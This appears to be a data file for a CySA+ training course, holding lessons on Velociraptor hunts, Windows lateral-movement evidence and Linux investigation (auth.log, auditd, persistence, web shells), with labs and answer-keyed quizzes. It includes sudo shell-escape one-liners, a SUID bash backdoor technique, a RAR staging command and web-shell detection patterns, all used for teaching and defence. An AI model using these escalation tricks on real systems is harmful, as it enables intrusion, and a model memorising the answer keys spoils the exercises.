<p>When a service exists on four hosts but its process runs on only three, you have found a fourth victim that a process-only hunt would have missed, and the event logs will tell you why the process is missing.</p>
<p>Lateral movement leaves a pattern on the <em>destination</em> host: a type 3 (network) logon (4624) from the source host's IP, then within seconds a 7045 service install. Tools that create a service remotely, like PsExec and its many clones, always produce this pair. The account in the 4624 is the stolen credential; the IP is the host the attacker is working from.</p>

<h4>Triage packages</h4>
<p>A <strong>triage package</strong> is a targeted copy of the forensic files that matter most, collected before anything on the host changes. It is not a full disk image: a full image of a 1 TB drive takes hours; a triage package takes minutes and is usually a few hundred megabytes to a couple of gigabytes. Velociraptor collects one with <code>Windows.KapeFiles.Targets</code>, which reuses the community KAPE target definitions.</p>
<table>
<tr><th>File</th><th>Why you want it</th></tr>
<tr><td><code>C:\\Windows\\System32\\winevt\\Logs\\*.evtx</code></td><td>All event logs: Security (4624, 4688, 4698), System (7045), Sysmon, Defender, PowerShell</td></tr>
<tr><td><code>C:\\Windows\\System32\\config\\SYSTEM</code>, <code>SOFTWARE</code>, <code>SAM</code>, <code>SECURITY</code></td><td>Machine registry hives: services, HKLM Run keys, IFEO, Winlogon, local accounts</td></tr>
<tr><td><code>C:\\Users\\&lt;user&gt;\\NTUSER.DAT</code></td><td>That user's HKCU hive: HKCU Run keys, recent files, typed paths</td></tr>
<tr><td><code>C:\\Users\\&lt;user&gt;\\AppData\\Local\\Microsoft\\Windows\\UsrClass.dat</code></td><td>Per-user class registrations (where HKCU COM hijacks live) and shellbags</td></tr>
<tr><td><code>C:\\Windows\\System32\\Tasks\\</code></td><td>Scheduled task XML definitions</td></tr>
<tr><td><code>C:\\Windows\\System32\\wbem\\Repository\\OBJECTS.DATA</code></td><td>The WMI repository, including permanent event subscriptions</td></tr>
<tr><td><code>C:\\Windows\\Prefetch\\*.pf</code>, <code>Amcache.hve</code></td><td>Evidence that programs ran, with run counts, times and hashes</td></tr>
<tr><td><code>$MFT</code></td><td>The NTFS Master File Table: every file's timestamps, including deleted ones</td></tr>
</table>
<p>Collect a triage package from every confirmed host <strong>before</strong> containment actions such as killing processes or reimaging. Velociraptor records a hash for every uploaded file, which supports chain of custody. For a host without the client, such as the Plant 2 PCs that lack EDR, Velociraptor can build an <strong>offline collector</strong>: a single pre-configured executable that someone runs locally and that writes a ZIP of the same files.</p>

<h4>Hunting without breaking things</h4>
<ul>
<li>Scope the hunt with labels and an OS condition. A Windows artifact sent to Linux servers just produces errors.</li>
<li>Set an expiry. A hunt left open for a month keeps collecting from laptops that reconnect, which may be what you want or may flood you.</li>
<li>Prefer read-only artifacts while scoping. Artifacts that kill processes or delete files belong to the containment phase, with approval.</li>
<li>Record every hunt in the ticket: artifact, parameters, scope, start time, and the hunt ID, so the findings can be reproduced.</li>
</ul>
<div class="callout"><strong>Exam tip:</strong> CySA+ expects you to know the difference between scanning a single system and querying a fleet, and to choose the right response action. If the question asks how to determine the scope of a compromise across many endpoints quickly, the answer is an EDR or fleet query (a hunt), not a manual review of each host and not a network scan. If it asks how to stop a confirmed infected host from spreading while keeping it available for investigation, the answer is EDR network isolation, not powering it off.</div>
` },
      lab: {
        title: 'Engineering fleet triage: 10 EDR detections and a scoping hunt',
        intro: `<p>Tuesday 2027-02-23, 10:00 CST. Monday's case on KST-ENG-WS-007 (10.10.30.57) led Dana Whitfield to pull every Kestrel EDR detection raised on the 10 hosts labeled <code>engineering</code> since Friday: eight Engineering desktops, the Engineering laptop KST-LT-0261 and the file server KST-FS-01 (10.20.2.20). Ten are waiting in the <strong>w7-queue</strong> set of the SOC Console. Each ticket has Investigate buttons that open the detection, the host or a search in Kestrel EDR (scenario: Engineering fleet). Some are the attacker, some are IT and approved software doing their jobs, and some are rules misfiring.</p>
<p>Then scope the intrusion with the EDR's fleet tools: hash pivots (prevalence), event searches across all hosts, and the Persistence search scope. Marcus also ran the Velociraptor Pslist and Autoruns hunts at 09:20 CST; their results open in Kestrel Search as lookup tables for stacking. Scoping is read-only: no isolation, kills or quarantine. A triage collection is allowed because it changes nothing on the host.</p>`,
        console: 'w7-queue',
        tools: [{ id: 'edr', scenario: 'w07-eng-fleet', label: 'Open Kestrel EDR (Engineering fleet)' }],
        search: { datasets: ['w07-hunt-pslist-2027-02-23', 'w07-hunt-autoruns-2027-02-23'], query: '| inputlookup hunt_pslist_2027_02_23 | stats dc(Fqdn) as hosts by Name, Exe | sort hosts', earliest: '02/23/2027:00:00:00', latest: '02/24/2027:00:00:00' },
        files: [
          { name: 'hunt-pslist-2027-02-23.csv', path: 'data/labs/w07/hunt-pslist-2027-02-23.csv', note: 'Windows.System.Pslist hunt results from 15:20 UTC, 486 rows from 10 hosts. Times UTC. Lookup hunt_pslist_2027_02_23 in Kestrel Search.' },
          { name: 'hunt-autoruns-2027-02-23.csv', path: 'data/labs/w07/hunt-autoruns-2027-02-23.csv', note: 'Windows.Sysinternals.Autoruns hunt results, 682 rows from 10 hosts (Logon, Tasks, Services, WMI and Image Hijacks). Time column CST. Lookup hunt_autoruns_2027_02_23.' }
        ],
        steps: [
          { text: 'Open the SOC Console set w7-queue and read all ten tickets before working any. In Kestrel EDR, open Incidents > Threats and match each ticket to its detection.', min: 5 },
          { text: 'Work KST-7101 to KST-7103. For each, open the host Timeline or Storyline from the ticket and find the one fact that decides the disposition. Submit your triage and compare it with the model answer.', min: 15 },
          { text: 'Work KST-7104 to KST-7106. Pivot on 203.0.113.52 and search every adm_jsmith logon across the fleet; note which logons came from 10.10.30.57 over NTLM and which from 10.10.40.12 over Kerberos.', min: 15 },
          { text: 'Work KST-7107 to KST-7110. For every detection on a signed or approved program, click its SHA-256 and check prevalence across the fleet before you decide.', min: 16 },
          { text: 'Scope the service: pivot on the svch0st.exe hash, search the Persistence scope for entry:WinDefendSvcHost, and read KST-FS-01\'s Storyline under svch0st.exe. Answer tasks 1 to 3.', min: 8 },
          { text: 'In Kestrel Search, stack the Autoruns hunt: | inputlookup hunt_autoruns_2027_02_23 | stats dc(Fqdn) as hosts by Category, Entry | sort hosts. Answer task 4.', min: 5 },
          { text: 'Collect a triage package from KST-ENG-WS-011 (its Remote Shell tab) and read the file list for each kind of persistence you found this week. Answer task 5.', min: 5 }
        ],
        tasks: [
          { q: 'Use the hash pivot in Kestrel EDR: on how many hosts has the svch0st.exe file (same SHA-256) been seen?', accept: ['4', 'four'], hint: 'Select svch0st.exe in any host\'s Storyline tab and click its SHA-256.', explain: 'Four: KST-ENG-WS-007, KST-ENG-WS-011 and KST-FS-01, where it runs as a service, and KST-ENG-WS-015, where the file was written over SMB and quarantined by Defender four seconds later. Prevalence counts every sighting of the file, not only running processes.' },
          { q: 'Which host has the WinDefendSvcHost service registered but no svch0st.exe process running?', accept: ['KST-ENG-WS-015', 'KST-ENG-WS-015.corp.kestrelmfg.example'], hint: 'Search the Persistence scope for entry:WinDefendSvcHost, then compare with the hosts running svch0st.exe.', explain: 'KST-ENG-WS-015 still has the service registered, but Defender quarantined the file (event 1117 at 02:40:16 UTC) and the service failed to start at Monday\'s boot. A process-only hunt would have called this host clean, but the attacker reached it with adm_jsmith from 10.10.30.57 (KST-7101).' },
          { q: 'What is the full path of the archive being created on KST-FS-01?', accept: ['C:\\ProgramData\\WinSvc\\d.rar', 'c:\\programdata\\winsvc\\d.rar'], hint: 'Follow the children of svch0st.exe on KST-FS-01 and read the r.exe command line.', explain: 'svch0st.exe started cmd.exe, which started r.exe (a renamed RAR command-line tool) with "a -r -hpKst#2027 C:\\ProgramData\\WinSvc\\d.rar D:\\Shares\\Engineering\\Drawings". The attacker is compressing the Engineering drawings share into a password-protected archive, which encrypts the file names too: staging for exfiltration (T1560.001). A dir in the Remote Shell tab shows it past 6 GB.' },
          { q: 'In the stacked Autoruns hunt (Kestrel Search), on how many hosts does the WinUpdMonitor WMI entry appear?', accept: ['2', 'two'], hint: '| inputlookup hunt_autoruns_2027_02_23 | search Entry=WinUpdMonitor | stats dc(Fqdn)', explain: 'Two: KST-ENG-WS-007 and KST-ENG-WS-011. Its filter fires once, between 240 and 325 seconds after boot, and runs mshta.exe against 203.0.113.52, which is exactly what KST-7104 caught on KST-ENG-WS-011.' },
          { q: 'In the triage package from KST-ENG-WS-011, which file holds the WMI permanent event subscriptions?', accept: ['OBJECTS.DATA', 'C/Windows/System32/wbem/Repository/OBJECTS.DATA', 'C:\\Windows\\System32\\wbem\\Repository\\OBJECTS.DATA'], hint: 'Look under the WMI repository folder in the package list.', explain: 'Permanent subscriptions are stored in the WMI repository, mainly OBJECTS.DATA under C:\\Windows\\System32\\wbem\\Repository. Offline parsers read it to list filters, consumers and bindings. The same package holds dkim\'s NTUSER.DAT (HKCU Run keys) and UsrClass.dat (per-user COM registrations).' }
        ]
      },
      check: { questions: [
        { q: 'An EDR alert confirms active malware on a finance laptop. The incident lead wants to stop the attacker from using the laptop while keeping it powered on for evidence collection. Which action is BEST?', options: ['Power off the laptop', 'Use the EDR to network-isolate the host', 'Block the user account in Entra ID only', 'Run a full antivirus scan'], answer: 1, explain: 'EDR isolation cuts all network traffic except the agent\'s channel to the console, so the attacker loses access while memory and processes stay intact for collection. Powering off destroys volatile evidence.' },
        { q: 'An analyst needs to know which of 1,200 Windows endpoints have a specific WMI consumer. What is the MOST efficient approach?', options: ['RDP to each host in turn and run Autoruns with the Microsoft filter on', 'Run a Velociraptor hunt with Windows.Persistence.PermanentWMIEvents', 'Run an Nmap scan of the corporate subnets with the WMI scripts enabled', 'Search the firewall logs for WMI traffic on TCP 135 between the hosts'], answer: 1, explain: 'A hunt runs the same artifact on every matching client and returns one combined result set. Manual review does not scale, and network scans and firewall logs cannot see the WMI repository on the host.' },
        { q: 'In VQL, what does the operator in WHERE Name =~ "svch0st" do?', options: ['Exact, case-sensitive string comparison', 'Regular-expression match', 'Assigns a value to Name', 'Tests that Name is not null'], answer: 1, explain: '=~ is a regular-expression match in VQL. Add (?i) at the start of the pattern for a case-insensitive match.' },
        { q: 'What is the difference between a Velociraptor collection and a hunt?', options: ['A collection runs on one client; a hunt runs the same artifact across many clients', 'A collection runs only on Linux clients; a hunt runs only on Windows clients', 'A collection gathers files only; a hunt runs VQL queries but cannot collect files', 'A collection runs on offline clients; a hunt runs only on clients that are online now'], answer: 0, explain: 'A collection targets one client. A hunt targets many, scoped by label or OS, and offline clients run it when they reconnect, as long as the hunt has not expired.' },
        { q: 'A Pslist hunt across 400 hosts returns 25,000 rows. Which technique BEST helps an analyst find unusual processes without knowing what to search for?', options: ['Sort the results by PID and review the lowest IDs on each host first', 'Stacking: count hosts per process name and path, then review the rarest', 'Delete the rows for signed processes and review the unsigned rows', 'Look only at processes owned by SYSTEM, since malware runs elevated'], answer: 1, explain: 'Stacking (least frequency of occurrence) shows what is rare across the fleet. Removing signed rows would hide LOLBins such as mshta.exe and rundll32.exe.' },
        { q: 'A hunt shows a malicious service registered on 4 hosts, but its process runs on only 3. What should the analyst conclude FIRST?', options: ['The fourth host is clean, because a service that is not running cannot do any harm', 'The attacker also reached the fourth host; check its logs for why the process is not running', 'The hunt result is unreliable for that host and must be rerun before anyone draws a conclusion', 'IT installed the service on that host during a software deployment that did not finish'], answer: 1, explain: 'The service registration is evidence the attacker reached the host. A missing process can mean it crashed or was quarantined, so check the event logs. Calling it clean would leave an attacker foothold in place.' },
        { q: 'Which pattern on a destination host BEST indicates remote service-based lateral movement such as PsExec?', options: ['Many 4625 failures for one account followed by a 4740 account lockout', 'A 4624 type 3 logon followed within seconds by a 7045 service install', 'A 4624 type 2 logon followed within seconds by a 4634 logoff event', 'A 1102 audit log cleared event followed by a 4688 for wevtutil.exe'], answer: 1, explain: 'Remote service tools authenticate over the network (type 3) and then create a service (7045). The 4624 tells you the account and source IP.' },
        { q: 'Why should an analyst collect a triage package before killing malicious processes or reimaging a host?', options: ['Reimaging is not allowed until legal has reviewed the package and approved the rebuild', 'Containment changes or destroys evidence such as event logs, registry state and execution artifacts', 'A triage package removes the malware automatically, so later containment steps go faster', 'The EDR cannot isolate a host until a triage package has been collected from that host'], answer: 1, explain: 'Killing processes, deleting files or reimaging changes the host. Preserving the key forensic files first means the timeline can still be built and findings can be verified later.' },
        { q: 'Several Plant 2 PCs have no EDR agent and no Velociraptor client. How can the SOC still gather a consistent triage package from them?', options: ['Ask each user to export their event logs and email them to the SOC', 'Use a Velociraptor offline collector run locally on each PC', 'Run an authenticated vulnerability scan that collects the logs', 'Wait until the EDR agent is deployed, then pull its history'], answer: 1, explain: 'An offline collector is a single pre-configured executable that collects the chosen artifacts and writes a ZIP, with no server connection needed. It gives the same evidence set as a normal collection.' },
        { q: 'Which statement about EDR telemetry is MOST accurate?', options: ['It records everything that ever happened on the host, including activity before the agent was installed', 'It records activity as it happens while the agent is running, for a limited retention period', 'It replaces the need for Windows event logs, because the agent captures the same data', 'It can see activity on nearby hosts without the agent, through the network sensor'], answer: 1, explain: 'EDR telemetry starts when the agent is installed and is kept for a limited window. Activity before installation, after retention expires, or on uncovered hosts is not there, which is why forensic collection still matters.' }
      ] },
      submit: {
        prompt: 'Write the scoping update Marcus will send to Dana Whitfield. Include: the list of affected hosts and the evidence for each; the lateral movement path with times (UTC and CST), source, account and method; what the attacker is doing on KST-FS-01 and why it is urgent; which hosts you consider clean and how confident you are; the searches, pivots and hunts you relied on; which of today\'s detections were benign and why; and your recommended next steps, including what to collect, which account to reset, and why containment should happen on all affected hosts at the same time.',
        minWords: 230,
        rubric: ['All four affected hosts identified with evidence for each, including the quarantined host', 'Lateral movement path with account, source IP and correct times in both time zones', 'Data staging on KST-FS-01 explained with its urgency', 'Searches and pivots named, benign detections explained, and confidence in clean hosts stated', 'Next steps cover triage collection, adm_jsmith credential reset and coordinated containment']
      }
    },
    {
      n: 3,
      title: 'Linux investigation',
      summary: 'Trace SSH brute force, a web shell, privilege escalation and cron persistence.',
      learn: { html: `
<p>Kestrel's public website runs on <strong>KST-WEB-01</strong> (172.16.10.10 in the DMZ, public IP 203.0.113.10), an Ubuntu 22.04 LTS server running nginx and PHP. On Wednesday morning 2027-02-24 a Tier 1 analyst finally worked a day-old Wazuh alert, "New user added to the system", for a new account on KST-WEB-01, and found that the account had logged on over SSH from an internet address at 02:11 UTC (20:11 CST on Tuesday). Nobody at Kestrel owns that account. Today you investigate a Linux host from its logs, its live state and its audit trail.</p>
<p>Linux investigation uses the same thinking as Windows (processes, network, persistence, files, accounts), but the evidence lives in different places and most of it is plain text you search with <code>grep</code>, <code>awk</code> and a few built-in commands.</p>

<h4>Where Linux keeps its evidence</h4>
<table>
<tr><th>Source</th><th>Location</th><th>What it records</th></tr>
<tr><td>Authentication log</td><td><code>/var/log/auth.log</code> on Debian and Ubuntu; <code>/var/log/secure</code> on Red Hat, Rocky, Alma and other RHEL-family systems</td><td>SSH logons and failures, sudo commands, su, account and group changes, cron sessions</td></tr>
<tr><td>System log</td><td><code>/var/log/syslog</code> (Debian, Ubuntu) or <code>/var/log/messages</code> (RHEL family)</td><td>Service messages, cron command lines, kernel messages</td></tr>
<tr><td>systemd journal</td><td>Binary files under <code>/var/log/journal/</code> (persistent) or <code>/run/log/journal/</code> (lost at reboot); read with <code>journalctl</code></td><td>Everything the services above log, with structured fields</td></tr>
<tr><td>Logon records</td><td><code>/var/log/wtmp</code> (read with <code>last</code>), <code>/var/log/btmp</code> (failed logons, read with <code>lastb</code>), <code>/var/log/lastlog</code> (read with <code>lastlog</code>)</td><td>Who logged on, from where, when, and for how long</td></tr>
<tr><td>Web server logs</td><td><code>/var/log/nginx/access.log</code> and <code>error.log</code> (Apache: <code>/var/log/apache2/</code> or <code>/var/log/httpd/</code>)</td><td>Every HTTP request: client IP, time, method, URL, status, size, user agent</td></tr>
<tr><td>Audit log</td><td><code>/var/log/audit/audit.log</code>, written by auditd</td><td>Kernel-level records of the files, commands and syscalls you chose to watch</td></tr>
<tr><td>Shell history</td><td><code>~/.bash_history</code> for each user</td><td>Commands typed in interactive bash shells</td></tr>
</table>
<p>Linux logs are usually in the server's local time zone. Kestrel's servers are set to UTC, so everything on KST-WEB-01 is UTC. Always check with <code>timedatectl</code> before you build a timeline.</p>

<h4>Reading auth.log</h4>
<p>Each line is a syslog record: timestamp, host name, program name with its process ID in brackets, then the message. The lines that matter most:</p>
<pre class="data">sshd[22871]: Invalid user postgres from 203.0.113.51 port 38114
sshd[22871]: Failed password for invalid user postgres from 203.0.113.51 port 38114 ssh2
sshd[23015]: Failed password for svc_build from 203.0.113.51 port 47702 ssh2
sshd[23390]: Accepted password for svc_build from 203.0.113.51 port 49930 ssh2
sshd[21544]: Accepted publickey for svc_build from 10.20.4.25 port 50418 ssh2: ED25519 SHA256:Qm4v...
sudo:   svc_build : TTY=pts/1 ; PWD=/home/svc_build ; USER=root ; COMMAND=/usr/bin/systemctl restart php8.1-fpm
useradd[23402]: new user: name=backupadm, UID=1005, GID=1005, home=/home/backupadm, shell=/bin/bash, from=/dev/pts/1
usermod[23417]: add 'backupadm' to group 'sudo'</pre>
<ul>
<li><strong>Invalid user</strong> means the account does not exist. Many invalid users from one IP is a username-guessing brute force.</li>
<li><strong>Failed password for &lt;user&gt;</strong> without "invalid user" means the account exists. That tells the attacker, and you, which names are real.</li>
<li><strong>Accepted password</strong> versus <strong>Accepted publickey</strong>: if an account normally logs on with a key from an internal address and suddenly logs on with a password from the internet, treat it as compromised.</li>
<li><strong>sudo</strong> lines record the user, the working directory, the target user and the full command. <code>COMMAND=list</code> means someone ran <code>sudo -l</code> to see what they are allowed to run, a classic first step after getting a shell.</li>
</ul>
<p>Counting is the core skill. These one-liners answer the first questions about any brute force:</p>
<pre class="data">grep "Failed password" /var/log/auth.log | awk '{print $(NF-3)}' | sort | uniq -c | sort -rn | head
grep "Failed password" /var/log/auth.log | grep -c " 203.0.113.51 "
grep "Accepted" /var/log/auth.log
grep -E "useradd|usermod|groupadd|passwd\\[" /var/log/auth.log</pre>
<p>The first counts failures per source IP: in a "Failed password" line, the IP is always the fourth field from the end. The second counts one IP's failures. The third shows every successful logon, which is the line that turns a noisy brute force into an incident.</p>
<p><code>last</code> reads wtmp and lists sessions with source and duration. It shortens user names to 8 characters by default, so <code>svc_build</code> shows as <code>svc_buil</code>; use <code>last -w</code> for full names. <code>lastlog</code> shows each account's most recent logon, which is a fast way to spot an account that should never log on interactively. <code>lastb</code> lists failed logons from btmp.</p>

<h4>journalctl</h4>
<p>On systemd distributions, the journal holds the same messages with structured fields you can filter on directly:</p>
<pre class="data">journalctl -u ssh --since "2027-02-10 09:00" --until "2027-02-10 10:30" --utc
journalctl _COMM=sudo --since yesterday
journalctl -u cron --since "2027-02-10 10:00" --utc
journalctl -p err -b             (errors since the last boot)
journalctl -o json-pretty -n 5   (structured output)</pre>
<p>On Ubuntu the SSH unit is <code>ssh</code>; on RHEL-family systems it is <code>sshd</code>. If the journal is volatile (stored under <code>/run</code>), it is lost at reboot, which is one more reason not to reboot a suspect server before you collect.</p>

<h4>Live state: processes, connections and open files</h4>
<table>
<tr><th>Command</th><th>What you get</th></tr>
<tr><td><code>ps auxf</code></td><td>All processes with user, start time and a tree (the <code>f</code>) showing parents and children</td></tr>
<tr><td><code>ps -eo pid,ppid,user,lstart,cmd</code></td><td>Exact start times and parent PIDs</td></tr>
<tr><td><code>ss -tulpn</code></td><td>Listening TCP and UDP sockets with the owning process</td></tr>
<tr><td><code>ss -tnp</code></td><td>Established TCP connections with the owning process</td></tr>
<tr><td><code>lsof -i</code> and <code>lsof -p &lt;pid&gt;</code></td><td>Network files, or every file a process has open, including its working directory</td></tr>
<tr><td><code>ls -l /proc/&lt;pid&gt;/exe</code>, <code>/proc/&lt;pid&gt;/cwd</code>, <code>/proc/&lt;pid&gt;/cmdline</code></td><td>The real binary behind a process (shown as "(deleted)" if the attacker removed it from disk), its working directory and its exact arguments</td></tr>
</table>
<p>The Linux equivalent of "Word spawned PowerShell" is <strong>the web server user spawning a shell</strong>. On Ubuntu, nginx and PHP-FPM run as <code>www-data</code>. A process tree where <code>php-fpm: pool www</code> has a child <code>sh</code> or <code>bash</code>, especially one holding a network connection, is a web shell or an exploited web application until proven otherwise.</p>

<h4>Accounts and privilege</h4>
<p><code>/etc/passwd</code> has one line per account: <code>name:x:UID:GID:comment:home:shell</code>. Check for new lines, for any account other than root with UID 0 (<code>awk -F: '$3==0' /etc/passwd</code>), and for service accounts with an interactive shell. Group membership in <code>/etc/group</code> matters as much: on Ubuntu, members of the <code>sudo</code> group can run any command as root (on RHEL the group is <code>wheel</code>).</p>
<p><strong>sudo</strong> rules live in <code>/etc/sudoers</code> and files under <code>/etc/sudoers.d/</code>. Read them with care. A rule like <code>svc_build ALL=(root) NOPASSWD: /usr/bin/less</code> looks harmless, but many ordinary programs can start a shell. <code>less</code> with <code>!sh</code>, <code>vim -c ':!sh'</code>, <code>tar</code> with checkpoint actions, <code>find</code> with <code>-exec</code>, and <code>awk 'BEGIN {system("/bin/sh")}'</code> all give a root shell when run through sudo. The GTFOBins project catalogs these. Granting sudo on any of them is the same as granting full root (T1548.003).</p>
<p>The <strong>SUID</strong> bit (set user ID) makes a program run as its owner, not as the person who started it. <code>passwd</code> needs it to update <code>/etc/shadow</code>. An attacker with root can copy <code>bash</code> somewhere quiet, give it to root, and set SUID; afterwards any user can run that copy with <code>-p</code> to get a root shell without sudo and without any sudo log line (T1548.001). Find SUID files with:</p>
<pre class="data">find / -xdev -perm -4000 -type f 2&gt;/dev/null</pre>
<p>Compare the list with a known-good build. Any SUID file in <code>/tmp</code>, <code>/var/tmp</code>, <code>/dev/shm</code> or a home directory is a red flag, and so is a SUID file whose hash matches a shell.</p>

<h4>Linux persistence</h4>
<table>
<tr><th>Mechanism</th><th>Where to look</th><th>ATT&amp;CK</th></tr>
<tr><td>Cron</td><td><code>/etc/crontab</code>, <code>/etc/cron.d/</code>, <code>/etc/cron.hourly|daily|weekly|monthly/</code>, user crontabs in <code>/var/spool/cron/crontabs/</code> (list with <code>crontab -l -u &lt;user&gt;</code>)</td><td>T1053.003</td></tr>
<tr><td>systemd timers and services</td><td><code>/etc/systemd/system/</code>, <code>/lib/systemd/system/</code>, user units in <code>~/.config/systemd/user/</code>; list with <code>systemctl list-timers --all</code> and <code>systemctl list-unit-files --state=enabled</code></td><td>T1053.006, T1543.002</td></tr>
<tr><td>New or modified accounts</td><td><code>/etc/passwd</code>, <code>/etc/shadow</code>, <code>/etc/group</code>, <code>/etc/sudoers.d/</code></td><td>T1136.001</td></tr>
<tr><td>SSH keys</td><td><code>~/.ssh/authorized_keys</code> for every user, including root</td><td>T1098.004</td></tr>
<tr><td>Shell start-up files</td><td><code>~/.bashrc</code>, <code>~/.profile</code>, <code>/etc/profile.d/</code></td><td>T1546.004</td></tr>
<tr><td>Web shell</td><td>Script files in the web root, often in upload or image folders</td><td>T1505.003</td></tr>
<tr><td>SUID backdoor</td><td>SUID copies of shells or interpreters</td><td>T1548.001</td></tr>
</table>
<p>A cron line has five time fields (minute, hour, day of month, month, day of week). Entries in <code>/etc/crontab</code> and <code>/etc/cron.d/</code> also have a user field before the command: <code>*/15 * * * * root /path/to/cmd</code> runs as root every 15 minutes. A cron entry that pipes a download straight into a shell, such as <code>curl ... | bash</code>, lets the attacker change the payload at any time without touching the server again. Each cron run also leaves a pair of "pam_unix(cron:session)" lines for its user in auth.log, so a new regular rhythm of root cron sessions is itself a clue.</p>

<h4>Web shells</h4>
<p>A <strong>web shell</strong> is a script placed on a web server that runs commands sent in HTTP requests. The smallest PHP web shell is one line: it takes a parameter and passes it to <code>system()</code>. Signs:</p>
<ul>
<li><strong>In the web root:</strong> a script file where only static files belong (a <code>.php</code> file in an image folder), recent modification times, and dangerous functions. <code>find /var/www -name "*.php" -mtime -7</code> and <code>grep -rlE "system\\(|shell_exec|passthru|eval\\(|base64_decode" /var/www</code> are the starting points.</li>
<li><strong>In the access log:</strong> repeated requests to one unusual script, from one or two IPs, with parameters that look like commands (<code>?c=id</code>, <code>?c=uname+-a</code>), usually with no referrer and small response sizes.</li>
<li><strong>In the process tree:</strong> <code>www-data</code> running <code>sh</code>, <code>bash</code>, <code>python3</code>, <code>curl</code> or <code>nc</code>.</li>
</ul>
<p>A request that tries to open a reverse shell often ends in a 504 Gateway Timeout from nginx, because PHP is still busy running the shell when nginx gives up waiting. The shell itself keeps running.</p>

<h4>Bash history</h4>
<p>Bash writes a user's commands to <code>~/.bash_history</code> when the shell exits. It has no timestamps unless <code>HISTTIMEFORMAT</code> was set, so you place the commands in time by correlating with other logs. Attackers erase or disable it (<code>history -c</code>, <code>unset HISTFILE</code>, linking the file to <code>/dev/null</code>), so an empty or missing history for an active account is itself suspicious. Commands run inside other shells, such as <code>/bin/sh</code> (which is <code>dash</code> on Ubuntu), never reach bash history at all. Velociraptor's <code>Linux.Sys.BashHistory</code> artifact collects every user's history across a fleet in one hunt.</p>

<h4>auditd: the Linux audit trail</h4>
<p>The Linux kernel has an audit subsystem that can record file access and system calls. The <strong>auditd</strong> daemon writes those records to <code>/var/log/audit/audit.log</code>. Nothing is recorded unless a rule asks for it. Rules live in <code>/etc/audit/rules.d/*.rules</code>, are loaded with <code>augenrules --load</code>, and <code>auditctl -l</code> lists what is active. Two kinds of rules:</p>
<pre class="data">-w /etc/sudoers.d/ -p wa -k sudoers
-a always,exit -F arch=b64 -S execve -F euid=0 -F auid&gt;=1000 -F auid!=unset -k rootcmd</pre>
<ul>
<li>A <strong>watch</strong> (<code>-w</code>) records access to a file or directory. <code>-p</code> sets which access: <code>r</code> read, <code>w</code> write, <code>x</code> execute, <code>a</code> attribute change (chmod, chown). <code>-k</code> attaches a search key.</li>
<li>A <strong>syscall rule</strong> (<code>-a always,exit</code>) records system calls that match filters. The example records every program executed with root privileges by a real logged-in user, which captures everything an attacker does after <code>sudo</code> or <code>su</code>.</li>
</ul>
<p>One event produces several records that share the same <code>msg=audit(timestamp:serial)</code>: <code>SYSCALL</code> (who and what), <code>EXECVE</code> (arguments), <code>PATH</code> (each file touched), <code>CWD</code> and <code>PROCTITLE</code> (the full command line, hex-encoded when it contains spaces). A raw record looks like this, trimmed:</p>
<pre class="data">type=SYSCALL msg=audit(1802250902.381:7834): arch=c000003e syscall=257 success=yes exit=3 items=2 ppid=23396 pid=23399 auid=1002 uid=0 gid=0 euid=0 suid=0 fsuid=0 egid=0 sgid=0 fsgid=0 tty=pts1 ses=9 comm="sh" exe="/usr/bin/dash" key="sudoers"
type=PROCTITLE msg=audit(1802250902.381:7834): proctitle=2F62696E2F7368002D70</pre>
<p>The timestamp is seconds since 1970 in UTC, <code>syscall=257</code> is <code>openat</code> on x86_64, and the proctitle hex decodes to <code>/bin/sh -p</code>. The most important field is <strong>auid</strong>, the audit (login) user ID. It is set when a user logs on and does not change through <code>sudo</code> or <code>su</code>. In this record <code>uid=0</code> says the process ran as root, but <code>auid=1002</code> says the human behind it logged on as UID 1002, <code>svc_build</code> on this example server. That is how auditd attributes root actions to a real account.</p>
<p><strong>ausearch</strong> finds and decodes records, and <code>-i</code> interprets numbers into names, syscalls and readable times:</p>
<pre class="data">ausearch -k sudoers -i                 all events for one key
ausearch -k rootcmd -i -ts 02/10/2027 09:00:00 -te 02/10/2027 10:30:00
ausearch -ua 1002 -i                   everything by auid, uid or euid 1002
aureport --summary                     counts by type; aureport -au (authentications), -x (executables)</pre>

<h4>Wazuh on Linux</h4>
<p>The Wazuh agent on KST-WEB-01 reads auth.log and other logs, decodes each line, and matches it against rules. Each rule has an ID, a description and a level from 0 to 15; Kestrel's SOC queue shows level 7 and above. The rules you will meet most on Linux:</p>
<table>
<tr><th>Rule</th><th>Level</th><th>Description</th></tr>
<tr><td>5710</td><td>5</td><td>sshd: Attempt to login using a non-existent user</td></tr>
<tr><td>5712</td><td>10</td><td>sshd: brute force trying to get access to the system. Non existent user.</td></tr>
<tr><td>5715</td><td>3</td><td>sshd: authentication success.</td></tr>
<tr><td>5402</td><td>3</td><td>Successful sudo to ROOT executed.</td></tr>
<tr><td>5902</td><td>8</td><td>New user added to the system.</td></tr>
<tr><td>550</td><td>7</td><td>Integrity checksum changed. (file integrity monitoring)</td></tr>
<tr><td>554</td><td>5</td><td>File added to the system. (file integrity monitoring)</td></tr>
</table>
<p>Notice the trap: a successful logon (5715) and a sudo to root (5402) are level 3, below the queue threshold, because they happen thousands of times a day legitimately. The brute force alert (5712) is level 10 and fires often against any internet-facing SSH server. The alert that matters, a <em>success after a brute force</em>, needs correlation: either a custom rule, or an analyst who checks for an "Accepted" line every time they close a brute-force alert.</p>
<p>Wazuh <strong>file integrity monitoring</strong> (syscheck) by default watches <code>/etc</code>, <code>/usr/bin</code>, <code>/usr/sbin</code>, <code>/bin</code>, <code>/sbin</code> and <code>/boot</code>, and scans every 12 hours unless real-time monitoring is turned on for a directory. A file added to <code>/etc/cron.d</code> is caught at the next scan, but rule 554 is level 5, below a level 7 queue threshold, so nobody sees it unless the threshold or the rule level is changed for sensitive paths. A web shell in <code>/var/www</code> or a SUID file in <code>/var/tmp</code> is not caught at all unless someone added those paths.</p>
<div class="callout"><strong>Exam tip:</strong> know the Linux file for each question. Failed and successful SSH logons: auth.log or secure. Who was logged on and when: last (wtmp). Failed logons: lastb (btmp). Accounts: /etc/passwd; password hashes: /etc/shadow; sudo rights: /etc/sudoers and sudoers.d. Scheduled persistence: cron directories and systemd timers. A process running as www-data or apache that spawns a shell points to a web shell.</div>
` },
      lab: {
        title: 'KST-WEB-01: brute force to root, web shell and persistence',
        intro: `<p>Wednesday 2027-02-24, 14:30 UTC (08:30 CST). KST-WEB-01 (172.16.10.10, public IP 203.0.113.10) is Kestrel's public web server, nginx and PHP on Ubuntu. This morning an SSH logon by an account nobody recognizes was escalated. You have two tools:</p>
<ul>
